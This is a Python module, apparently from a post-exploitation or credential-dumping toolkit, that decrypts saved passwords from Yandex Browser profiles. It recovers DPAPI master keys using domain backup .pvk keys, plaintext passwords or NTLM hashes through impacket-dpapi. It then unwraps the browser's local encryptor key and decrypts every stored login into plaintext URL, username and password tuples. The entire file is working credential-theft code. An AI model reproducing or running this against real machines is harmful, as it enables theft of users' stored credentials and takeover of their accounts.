import os
import json
import base64
import hashlib
import sqlite3
import re
import subprocess
from Cryptodome.Cipher import AES
from Cryptodome.Hash import SHA1 as CryptoSHA1

try:
    import dploot.lib.dpapi as dp
except ImportError:
    dp = None


def _find_masterkey_files(protect_dir):
    result = []
    for name in os.listdir(protect_dir):
        path = os.path.join(protect_dir, name)
        if os.path.isfile(path) and name not in ('Preferred', 'BK-TEST') and not name.startswith('BK-'):
            result.append(path)
    return result


def _load_local_state_blob(path):
    with open(path, 'rb') as fh:
        j = json.load(fh)
    enc = j.get('os_crypt', {}).get('encrypted_key')
    if not enc:
        raise ValueError("Local State has no os_crypt.encrypted_key")
    b = base64.b64decode(enc)
    if b.startswith(b'DPAPI'):
        return b[5:]
    return b


def _make_holder_from_sha1hex(h):
    class H:
        pass
    o = H()
    o.sha1 = h.lower()
    return o


def _dump_raw(out, label, log_fn, skip_banner=True):
    lines = []
    for src, stream in (("stdout", out.stdout or ""), ("stderr", out.stderr or "")):
        for line in stream.splitlines():
            s = line.strip()
            if not s:
                continue
            if skip_banner and (s.startswith("Impacket v") or s.startswith("Copyright")):
                continue
            lines.append((src, line))
    if not lines:
        return
    log_fn(f"{label} — raw output:")
    for src, line in lines:
        if src == "stderr":
            log_fn(f"  stderr: {line}")
        else:
            log_fn(f"  {line}")


def _extract_local_encryptor_key(cursor, master_local_key, log_info=None):
    def _log(msg):
        if log_info:
            log_info(msg)

    cursor.execute("SELECT value FROM meta WHERE key = 'local_encryptor_data'")
    row = cursor.fetchone()
    if not row:
        _log("yandex: no local_encryptor_data in meta")
        return None
    blob = row[0]
    if isinstance(blob, str):
        blob = blob.encode()
    idx = blob.find(b'v10')
    if idx == -1:
        _log("yandex: v10 marker not found in local_encryptor_data")
        return None
    _log(f"yandex: v10 marker found at offset {idx}")
    gcm_payload = blob[idx + 3: idx + 3 + 96]
    nonce = gcm_payload[:12]
    ciphertext = gcm_payload[12:-16]
    tag = gcm_payload[-16:]
    try:
        cipher = AES.new(master_local_key, AES.MODE_GCM, nonce=nonce)
        decrypted = cipher.decrypt_and_verify(ciphertext, tag)
    except Exception as e:
        _log(f"yandex: local_encryptor_data decryption failed: {e}")
        return None
    if int.from_bytes(decrypted[:4], 'little') != 0x20120108:
        _log(f"yandex: local_encryptor_data has invalid signature: {decrypted[:4].hex()}")
        return None
    _log("yandex: local_encryptor_data decrypted successfully")
    return decrypted[4:36]


def _decrypt_password_gcm(enc_key, blob, aad):
    if isinstance(blob, memoryview):
        blob = bytes(blob)
    nonce = blob[:12]
    ciphertext = blob[12:-16]
    tag = blob[-16:]
    cipher = AES.new(enc_key, AES.MODE_GCM, nonce=nonce)
    cipher.update(aad)
    return cipher.decrypt_and_verify(ciphertext, tag).decode(errors='ignore')


def _try_masterkey(mk_path, sid, cred, backup_keys, dpapi_blob, log_info, log_debug=None):
    def _log(msg):
        if log_info:
            log_info(msg)

    def _dbg(msg):
        if log_debug:
            log_debug(msg)

    # 1. Try .pvk
    for bk in backup_keys:
        _log(f"yandex: trying .pvk {os.path.basename(bk)} for {os.path.basename(mk_path)}")
        cmd = ['impacket-dpapi', 'masterkey', '-file', mk_path, '-pvk', bk]
        out = None
        try:
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
            m = re.search(r'Decrypted key:\s+(0x[0-9a-fA-F]+)', out.stdout)
            if m:
                raw = bytes.fromhex(m.group(1).replace('0x', ''))
                sha1hex = hashlib.sha1(raw).hexdigest()
                holder = _make_holder_from_sha1hex(sha1hex)
                try:
                    decrypted_local = dp.decrypt_blob(dpapi_blob, holder)
                except Exception as e:
                    _log(f"yandex: decrypt_blob failed with .pvk: {e}")
                    continue
                if decrypted_local:
                    _log("yandex: Local State decrypted via .pvk")
                    return decrypted_local[:32]
        except Exception as e:
            _log(f"yandex: .pvk error: {e}")
        if out is not None:
            _log(f"yandex: .pvk {os.path.basename(bk)} did not decrypt {os.path.basename(mk_path)}")
            _dump_raw(
                out,
                f"yandex: .pvk {os.path.basename(bk)} did not decrypt {os.path.basename(mk_path)}",
                _dbg,
            )

    # 2. Try password or NTLM hash
    if not cred or cred['type'] not in ('password', 'hash'):
        return None

    if cred['type'] == 'password':
        cmd = ['impacket-dpapi', 'masterkey', '-file', mk_path, '-sid', sid, '-password', cred['secret']]
        label = "password"
    else:
        cmd = ['impacket-dpapi', 'masterkey', '-file', mk_path, '-sid', sid, '-key', f"0x{cred['secret']}"]
        label = "hash"

    _log(f"yandex: trying {label} for {os.path.basename(mk_path)}")
    out = None
    try:
        out = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        m = re.search(r'Decrypted key:\s+(0x[0-9a-fA-F]+)', out.stdout)
        if m:
            raw = bytes.fromhex(m.group(1).replace('0x', ''))
            sha1hex = hashlib.sha1(raw).hexdigest()
            holder = _make_holder_from_sha1hex(sha1hex)
            try:
                decrypted_local = dp.decrypt_blob(dpapi_blob, holder)
            except Exception as e:
                _log(f"yandex: decrypt_blob failed with {label}: {e}")
                return None
            if decrypted_local:
                _log(f"yandex: Local State decrypted via {label}")
                return decrypted_local[:32]
    except Exception as e:
        _log(f"yandex: {label} error: {e}")
    if out is not None:
        _log(f"yandex: {label} did not decrypt {os.path.basename(mk_path)}")
        _dump_raw(
            out,
            f"yandex: {label} did not decrypt {os.path.basename(mk_path)}",
            _dbg,
        )
    return None


def decrypt_yandex_profile(yandex_base, protect_dirs, creds, backup_keys,
                           log_info=None, log_debug=None):
    def _log(msg):
        if log_info:
            log_info(msg)

    if dp is None:
        return None, "dploot not installed (required for Yandex)"

    local_state = os.path.join(yandex_base, 'Local State')
    if not os.path.isfile(local_state):
        return None, "Local State not found in Yandex"

    ya_passman = None
    for pname in ['Default', 'Profile 1', 'Profile 2', 'Profile 3']:
        candidate = os.path.join(yandex_base, pname, 'Ya Passman Data')
        if os.path.isfile(candidate):
            ya_passman = candidate
            break
    if not ya_passman:
        return None, "Ya Passman Data not found in Yandex"

    _log(f"yandex: Local State = {local_state}")
    _log(f"yandex: Ya Passman Data = {ya_passman}")

    try:
        dpapi_blob = _load_local_state_blob(local_state)
    except Exception as e:
        return None, f"Failed to load Local State: {e}"

    _log(f"yandex: loaded DPAPI blob ({len(dpapi_blob)} bytes)")

    master_local_key = None
    for pdir in protect_dirs:
        sid = os.path.basename(pdir)
        mk_files = _find_masterkey_files(pdir)
        if not mk_files:
            _log(f"yandex: no master key files in {pdir}")
            continue
        for mk_path in mk_files:
            _log(f"yandex: trying master key {os.path.basename(mk_path)}")
            for cred in creds:
                key = _try_masterkey(mk_path, sid, cred, backup_keys, dpapi_blob, _log, log_debug)
                if key:
                    master_local_key = key
                    break
            if master_local_key:
                break
        if master_local_key:
            break

    if not master_local_key:
        return None, "Failed to decrypt Local State with any master key"

    try:
        conn = sqlite3.connect(ya_passman)
        cur = conn.cursor()
    except Exception as e:
        return None, f"Failed to open Ya Passman Data: {e}"

    enc_key = _extract_local_encryptor_key(cur, master_local_key, _log)
    if not enc_key:
        conn.close()
        return None, "Failed to extract enc_key from local_encryptor_data"

    try:
        cur.execute("SELECT origin_url, username_element, username_value, password_element, password_value, signon_realm FROM logins")
        rows = cur.fetchall()
    except Exception as e:
        conn.close()
        return None, f"Failed to read logins: {e}"

    _log(f"yandex: found {len(rows)} logins")

    results = []
    for url, username_elem, username_val, password_elem, password_blob, signon_realm in rows:
        if not password_blob:
            continue
        aad_string = f"{url or ''}\0{username_elem or ''}\0{username_val or ''}\0{password_elem or ''}\0{signon_realm or ''}"
        aad = CryptoSHA1.new(aad_string.encode()).digest()
        try:
            password = _decrypt_password_gcm(enc_key, password_blob, aad)
            results.append((url, username_val, password))
        except Exception as e:
            _log(f"yandex: failed to decrypt login for {url}: {e}")
            continue
    conn.close()
    return results, None
